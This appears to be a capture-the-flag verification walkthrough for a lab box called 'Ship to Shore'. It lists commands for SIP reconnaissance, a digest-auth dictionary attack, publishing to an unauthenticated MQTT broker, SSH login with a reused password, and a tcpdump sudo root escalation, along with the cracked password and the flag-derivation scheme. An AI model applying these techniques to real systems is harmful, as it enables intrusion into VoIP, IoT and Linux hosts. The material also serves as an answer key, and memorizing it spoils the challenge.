# Fathomline — Ship to Shore: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend), attacking entirely from outside the container: a
real SIP OPTIONS/REGISTER recon, a real REGISTER digest-auth
dictionary attack against `chan_sip`, a real inbound call answered
and negotiated over real RTP with real RFC4733 DTMF decoded off the
wire, a real publish to a real no-ACL mosquitto broker, and a real
SSH + `tcpdump` GTFOBins root escalation. No box bugs found. All 10
flags cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]` wrapped in
`HLC{...}`.

## Attacker-side environment note (not a box bug)

When acting as the registered SIP endpoint (so Asterisk can call you
back with a real INVITE/RTP), the IP you advertise in
Via/Contact/SDP must be reachable *from inside the container* — the
Docker bridge gateway IP works (e.g. `docker inspect <container>
--format '{{json .NetworkSettings.Networks}}'` → `.Gateway`, which is
also a real interface address on the host itself, confirmed via
`ip addr`). However, the Linux kernel refuses to send a UDP datagram
sourced from that gateway IP to a *destination* of `127.0.0.1` —
`sendto()` fails with `PermissionError: [Errno 1] Operation not
permitted` (loopback destinations only route out via `lo`, and a
socket bound to a different local address can't use it). Fix: address
the box's published SIP port via the host's real routable interface
IP (e.g. `ip -4 addr show`, any non-loopback/non-bridge address)
instead of `127.0.0.1` — Docker's port publishing listens on
`0.0.0.0` so this reaches the same container.

## Full verified chain

```
python3 vm/scripts/sip_verify_tool.py banner <host> <sip_port>                 # Flag 1
python3 vm/scripts/sip_verify_tool.py realm <host> <sip_port> 1002             # Flag 2
python3 vm/scripts/sip_verify_tool.py crack <host> <sip_port> 1002 docker/wordlist-shiptoshore.txt
# -> fathom2024

mosquitto_sub -h <host> -p <mqtt_port> -t fathomline/vessel/4471/ops/sip-alert  # Flag 3 (fires on the successful crack)

python3 vm/scripts/sip_verify_tool.py listen-call <host> <sip_port> 1002 fathom2024 <your-gateway-reachable-ip> 75
# registers as 1002, waits for the scheduled shore-dispatch call,
# answers it, negotiates RTP, decodes RFC4733 DTMF -> Flag 4 + PIN

mosquitto_sub -h <host> -p <mqtt_port> -t fathomline/vessel/4471/ops/dtmf-alert # Flag 5
mosquitto_sub -h <host> -p <mqtt_port> -t fathomline/vessel/4471/ops/notice     # Flag 6 (no-ACL broker recon leak)

mosquitto_pub -h <host> -p <mqtt_port> -t fathomline/vessel/4471/engine/override \
    -m '{"cmd":"override_release","pin":"<decoded-PIN>"}'
mosquitto_sub -h <host> -p <mqtt_port> -t fathomline/vessel/4471/ops/ack        # Flag 7

ssh voipops@<host> -p <ssh_port>   # password: fathom2024 (reused from SIP/1002)
cat user.txt                        # Flag 8
cat notes.txt                       # Flag 9 + hint toward passwordless sudo on `tcpdump`

# tcpdump GTFOBins checkpoint escalation:
sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/rootcmd.sh -Z root &
ping -c1 127.0.0.1   # trigger a rotation
cat /tmp/rootcmd.sh.out   # Flag 10 (rootcmd.sh runs as root via -z)
```

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-legendary-shiptoshore:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
